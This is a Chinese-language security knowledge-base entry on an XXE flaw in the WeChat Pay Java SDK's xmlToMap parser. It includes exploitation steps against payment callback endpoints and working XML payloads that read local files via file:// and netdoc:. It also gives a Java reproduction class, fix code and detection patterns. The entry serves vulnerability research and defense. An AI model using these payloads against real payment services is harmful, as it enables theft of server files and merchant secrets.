---
id: web-generic-xxe-wxpay-sdk-xmltomap-documentbuilder-parse
title: 微信支付 Java SDK WXPayUtil.xmlToMap 未禁外部实体解析回调 XML：DocumentBuilder.parse 直读 file:// 与 netdoc 本地文件
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-wxpay-sdk-xmltomap-documentbuilder-parse
tags:
- java
- xxe
- wxpay
- sdk
- documentbuilder
- file-read
- netdoc
- payment
- external-entity
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1398
  verified_at: '2026-12-19T23:14:59+08:00'
  notes: 已对照原文实例二及 img/19-22 核对：WXPayUtil.xmlToMap 经 WXPayXmlUtil.newDocumentBuilder 后直接 documentBuilder.parse(stream)、file:///d:/1.txt 与 netdoc:/d:/1.txt 均输出 {XXE=XXE ATTACK}、四项 setFeature 修复代码均与原文一致；原文仅说明分析对象为 wxpay-sdk java_sdk_v3.0.9 未声明受影响版本，affected_versions 为空正确。
url: /docs/web/generic/xxe/web-generic-xxe-wxpay-sdk-xmltomap-documentbuilder-parse/
draft: false
kb_aliases:
- WXPayUtil.xmlToMap XXE
- 微信支付 SDK XXE
- wxpay xmlToMap 外部实体
- WXPayXmlUtil newDocumentBuilder
---

## 一句话结论

微信支付 Java SDK 的 `WXPayUtil.xmlToMap(String strXML)` 用于把 XML 转成 `Map`，内部用 `WXPayXmlUtil.newDocumentBuilder()` 取 `DocumentBuilder` 后直接 `documentBuilder.parse(new ByteArrayInputStream(strXML.getBytes("UTF-8")))`，没有关闭 DOCTYPE/外部实体；当服务端把攻击者可控的 XML（典型是支付结果的异步通知回调请求体）交给 `xmlToMap` 时，`<!ENTITY xxe SYSTEM "file:///...">` 就会被解析，把服务器本地文件读进返回的 `Map`（子节点文本即实体展开后的文件内容），或改 `netdoc:` 协议读文件，无回显时也能借外部实体发起 OOB 请求。

## 原理

- **SDK 的解析流程**：`WXPayUtil.xmlToMap` 先 `Map<String,String> data = new HashMap<>()`，再用 `WXPayXmlUtil.newDocumentBuilder()` 创建 `DocumentBuilder`，把传入的 `strXML` 转为 `ByteArrayInputStream` 后 `documentBuilder.parse(stream)`，随后遍历根节点子节点：`data.put(element.getNodeName(), element.getTextContent())`。也就是说每个子元素的文本内容会进入 Map 的值。
- **未加固的解析器**：`WXPayXmlUtil.newDocumentBuilder()` 里构造 `DocumentBuilderFactory` 时没有设置任何禁用特性（`disallow-doctype-decl`、`external-general-entities`、`external-parameter-entities`、`load-external-dtd` 均为默认值：允许 DOCTYPE、允许外部实体）。Java 默认的 `DocumentBuilder` 因而会去加载 `SYSTEM` 指定的 URI。
- **攻击者可控的输入**：微信支付异步通知接口收到的是商家到账结果 XML，请求方即可控；SDK 示例代码直接 `xmlToMap(requestBody)` 解析，攻击者向该回调地址 POST 恶意 XML 即触发。任何把外部输入 XML 交给 `xmlToMap` 的业务点同理。
- **为什么能读到文件**：实体 `&xxe;` 出现在某个子元素的文本节点里，解析器展开时用文件内容替换它，`getTextContent()` 把这个值放进 Map；如果业务把 Map 回显、写日志或拼进后续响应，就直接泄露文件；即使不回显，解析器也已经完成了外部实体请求（可 OOB 外带/探测）。
- **netdoc 作为 file 的替代**：Java 的 `netdoc:/路径` 与 `file://` 一样能读本地文件；当 `file:` 被过滤时可换 `netdoc:`。
- **官方修复方向**：在 `WXPayXmlUtil` 的工厂上设置 `http://apache.org/xml/features/disallow-doctype-decl=true`、`load-external-dtd=false`、`http://xml.org/sax/features/external-general-entities=false`、`external-parameter-entities=false`。
- **原文证据**：原文贴出 `xmlToMap` 源码（截图）并用 SDK 写测试类 `xmlToMap(xmlStr)` 本地运行，读 `d:/1.txt` 与 `netdoc:/d:/1.txt` 均成功，输出 `{XXE=XXE ATTACK}`；原文未明示受影响版本区间，截图所示分析对象为 wxpay-sdk java_sdk_v3.0.9。

## 触发条件

- 服务端使用微信支付 Java SDK，并在处理回调/业务 XML 时调用 `WXPayUtil.xmlToMap`（未升级到修复版或未自行加固 `WXPayXmlUtil`）。
- 传给 `xmlToMap` 的 XML 字符串可以由外部请求者控制（如异步支付结果通知接口）。
- 解析结果（Map 值）可回显到响应/日志，或者目标允许向外发起请求做 OOB。
- 解析器进程对目标文件有读权限。

## 利用步骤

1. 定位调用 `WXPayUtil.xmlToMap` 的入口：典型是接收微信支付异步结果通知的回调 URL（原样把 POST body 传给 xmlToMap）。
2. 构造带 DOCTYPE 外部实体的 XML，声明 `&xxe;` 放在某个子元素里。
3. POST 到回调接口，观察响应或日志中该子节点的值是否变成文件内容。
4. 若 `file://` 被过滤，改用 `netdoc:/` 协议；若接口无回显，改用外部 DTD 参数实体做 OOB 外带或仅靠出站请求确认。
5. 读取配置文件、密钥、源码等敏感信息（原文场景中强调可读商家敏感数据伪造支付通知）。

## PoC

```xml
<?xml version='1.0' encoding='utf-8'?>
<!DOCTYPE XDSEC [
<!ENTITY xxe SYSTEM 'file:///d:/1.txt'>]>
<XDSEC>
<XXE>&xxe;</XXE>
</XDSEC>
```

netdoc 变体（`file://` 不可用时）：

```xml
<?xml version='1.0' encoding='utf-8'?>
<!DOCTYPE XDSEC [
<!ENTITY xxe SYSTEM 'netdoc:/d:/1.txt'>]>
<XDSEC>
<XXE>&xxe;</XXE>
</XDSEC>
```

SDK 侧复现代码（原文测试类）：

```java
import java.util.Map;
import static com.github.wxpay.sdk.WXPayUtil.xmlToMap;

public class T {
    public static void main(String[] args) throws Exception {
        String xmlStr = "<?xml version='1.0' encoding='utf-8'?>\r\n"
                + "<!DOCTYPE XDSEC [\r\n"
                + "<!ENTITY xxe SYSTEM 'file:///d:/1.txt'>]>\r\n"
                + "<XDSEC>\r\n"
                + "<XXE>&xxe;</XXE>\r\n"
                + "</XDSEC>";
        Map<String, String> test = xmlToMap(xmlStr);
        System.out.println(test);   // 输出 {XXE=<1.txt 内容>}
    }
}
```

## 变体与关联

- **netdoc 协议**：Java `netdoc:/path` 与 `file://` 等效，见 [[web-generic-xxe-java-netdoc-file-directory-listing]]。
- **有回显文件读取**：一般化的 Java XML 解析器默认不安全面见 [[web-generic-xxe-inband-file-read-default-insecure]]。
- **无回显**：外部 DTD + 参数实体 OOB 外带见 [[web-generic-xxe-oob-exfil]]；无外网时用本地 DTD 报错回显见 [[web-generic-xxe-local-dtd-error-based]]。
- **其它 SDK 的同类 sink**：同为 Java 解析回调/业务 XML 的 `DocumentBuilderFactory`/`SAXReader` 默认配置问题（如 [[web-generic-xxe-crmeb-java-wechat-webhook-saxreader]]）。
- **修复要点**：在 `WXPayXmlUtil` 的工厂上关闭 DOCTYPE 与外部实体；WAF 识别 XML 中的 `DOCTYPE`/`ENTITY`/`SYSTEM` 仅作缓解。

## 检测与防御

- **修复 SDK**：升级到已修复的微信支付 SDK；或在自定义 `newDocumentBuilder()` 中设置：
  `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`、
  `factory.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false)`、
  `factory.setFeature("http://xml.org/sax/features/external-general-entities", false)`、
  `factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false)`。
- **检测**：回调/XML 请求体出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`file://`、`netdoc:`；接口响应或日志中出现文件内容特征（`root:x:0:0:` 等）。
- **加固**：对回调 XML 先做白名单结构校验再解析；服务进程低权限运行；限制解析器的协议与出网；错误信息不回显解析细节。
